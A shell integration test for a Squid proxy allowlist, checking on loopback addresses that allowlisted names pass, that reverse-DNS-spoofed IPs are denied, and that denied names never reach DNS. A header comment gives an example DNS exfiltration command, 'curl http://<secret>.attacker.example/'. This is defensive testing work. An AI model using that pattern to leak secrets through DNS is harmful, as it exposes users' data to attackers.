#!/bin/sh
# Integration test of the proxy allowlist with a real Squid: runs
# proxy/squid.conf and proxy/reload-allowlist.sh against a local DNS server
# and checks what gets through.
#
# Needs root (ports 53 and 80 on loopback addresses), squid, dnsmasq, curl
# and python3:  sudo scripts/test-proxy.sh
#
# What it checks:
#   - an allowlisted name is allowed, another name is denied
#   - a URL with an IP address is denied even if the REVERSE DNS of that
#     address names an allowlisted host. Without "dstdomain -n" Squid looks up
#     the PTR record and compares it with the allowlist, so anyone who
#     controls the reverse DNS of an address could name it "pypi.org".
#   - the same for a host:port entry and for a project allowlist
#   - a denied name is never resolved: no DNS query for it reaches the DNS
#     server (else "curl http://<secret>.attacker.example/" leaks the secret
#     to the attacker's DNS server although the request gets a 403), while
#     IP, IP:port and project IP entries keep working
set -eu
repo=$(cd "$(dirname "$0")/.." && pwd)
for tool in squid dnsmasq curl python3; do
  command -v "$tool" >/dev/null || { echo "missing: $tool" >&2; exit 2; }
done
[ "$(id -u)" = 0 ] || { echo "run as root (sudo $0)" >&2; exit 2; }

dns=127.0.0.2      # test DNS server
web=127.0.0.3      # "allowed.test"; its PTR says allowed.test too
ptr=127.0.0.4      # PTR allowed.test, PTR-only: no name on any list points here
ptrhp=127.0.0.5    # PTR hostport.test (host:port entry)
ptrproj=127.0.0.6  # PTR project.test (project allowlist)
ipent=127.0.0.7    # IP entry of the global allowlist
iphp=127.0.0.8     # IP:port entry (port 80)
ipproj=127.0.0.9   # IP entry of the project allowlist
port=3199          # the proxy under test

tmp=$(mktemp -d)
chmod 755 "$tmp"
pids=""
cleanup() {
  for p in $pids; do kill "$p" 2>/dev/null || true; done
  rm -r -f -- "$tmp"
}
trap cleanup EXIT

mkdir "$tmp/www" "$tmp/allow" "$tmp/projects" "$tmp/sessions" "$tmp/out"
echo ok > "$tmp/www/index.html"
printf 'allowed.test\nhostport.test:80\n%s\n%s:80\n' $ipent $iphp > "$tmp/allow/test.txt"
printf 'project.test\n%s\n' $ipproj > "$tmp/projects/proj-1.txt"
echo "127.0.0.0/8 proj-1" > "$tmp/sessions/s1.txt"

dnsmasq --keep-in-foreground --no-resolv --no-hosts --listen-address=$dns --bind-interfaces \
  --log-queries --log-facility="$tmp/dns.log" \
  --address=/allowed.test/$web --address=/hostport.test/$web --address=/project.test/$web \
  --ptr-record=3.0.0.127.in-addr.arpa,allowed.test \
  --ptr-record=4.0.0.127.in-addr.arpa,allowed.test \
  --ptr-record=5.0.0.127.in-addr.arpa,hostport.test \
  --ptr-record=6.0.0.127.in-addr.arpa,project.test >"$tmp/dnsmasq.log" 2>&1 &
pids="$pids $!"
for ip in $web $ptr $ptrhp $ptrproj $ipent $iphp $ipproj; do
  (cd "$tmp/www" && exec python3 -m http.server 80 --bind "$ip") >/dev/null 2>&1 &
  pids="$pids $!"
done

ALLOWLIST_DIRS="$tmp/allow" PROJECT_DIR="$tmp/projects" SESSION_DIR="$tmp/sessions" ALLOWLIST_OUT="$tmp/out" \
  sh "$repo/proxy/reload-allowlist.sh" >/dev/null
sed -e "s#/run/squid#$tmp/out#g" -e "s#^http_port .*#http_port 127.0.0.1:$port#" \
    -e "s#stdio:/dev/stdout#stdio:$tmp/squid.log#" "$repo/proxy/squid.conf" > "$tmp/squid.conf"
echo "dns_nameservers $dns" >> "$tmp/squid.conf"
chmod -R a+rwX "$tmp"
squid -N -f "$tmp/squid.conf" >"$tmp/squid.out" 2>&1 &
pids="$pids $!"

i=0
until curl -s -o /dev/null -m 2 --noproxy '' -x "http://127.0.0.1:$port" "http://denied.test/"; do
  i=$((i + 1))
  [ "$i" -lt 30 ] || { echo "squid did not start:" >&2; cat "$tmp/squid.out" >&2; exit 1; }
  sleep 1
done

fail=0
check() { # check <want http code> <url> <what>
  got=$(curl -s -o /dev/null -m 15 --noproxy '' -x "http://127.0.0.1:$port" -w '%{http_code}' "$2" || true)
  if [ "$got" = "$1" ]; then
    echo "ok    $got  $3"
  else
    echo "FAIL  $got (want $1)  $3  [$2]"
    fail=1
  fi
}
check 200 "http://allowed.test/"   "allowlisted name"
check 200 "http://hostport.test/"  "allowlisted host:port"
check 200 "http://project.test/"   "host of the project allowlist"
check 403 "http://denied.test/"    "name that is not on the list"
check 403 "http://$web/"           "IP address of an allowlisted host (the list holds names)"
check 403 "http://$ptr/"           "IP address whose reverse DNS names an allowlisted host"
check 403 "http://$ptrhp/"         "IP address whose reverse DNS names a host:port entry"
check 403 "http://$ptrproj/"       "IP address whose reverse DNS names a project host"
check 200 "http://$ipent/"         "IP entry"
check 200 "http://$iphp/"          "IP:port entry"
check 200 "http://$ipproj/"        "IP entry of the project allowlist"
check 403 "http://leak-http.denied.test/"      "denied name (HTTP)"
check 403 "http://leak-port.denied.test:80/"   "denied name on the port of an IP:port entry"
# CONNECT: the proxy's answer is in http_connect, curl itself fails
got=$(curl -s -o /dev/null -m 15 --noproxy '' -x "http://127.0.0.1:$port" -w '%{http_connect}' "https://leak-connect.denied.test/" || true)
if [ "$got" = 403 ]; then echo "ok    $got  denied name (CONNECT)"; else echo "FAIL  $got (want 403)  denied name (CONNECT)"; fail=1; fi

# no DNS query for any denied name (the start loop above asked for one too)
sleep 1
if grep -i 'query\[.*denied\.test' "$tmp/dns.log"; then
  echo "FAIL  the proxy resolved denied names (DNS exfiltration), see above"
  fail=1
else
  echo "ok    no DNS query for denied names"
fi
grep -q 'query\[.*allowed\.test' "$tmp/dns.log" || { echo "FAIL  no DNS query in the log at all (dnsmasq logging broken?)"; fail=1; }
[ "$fail" = 0 ] || { echo "--- squid log:"; cat "$tmp/squid.log" 2>/dev/null; exit 1; }
echo "proxy allowlist: all checks passed"
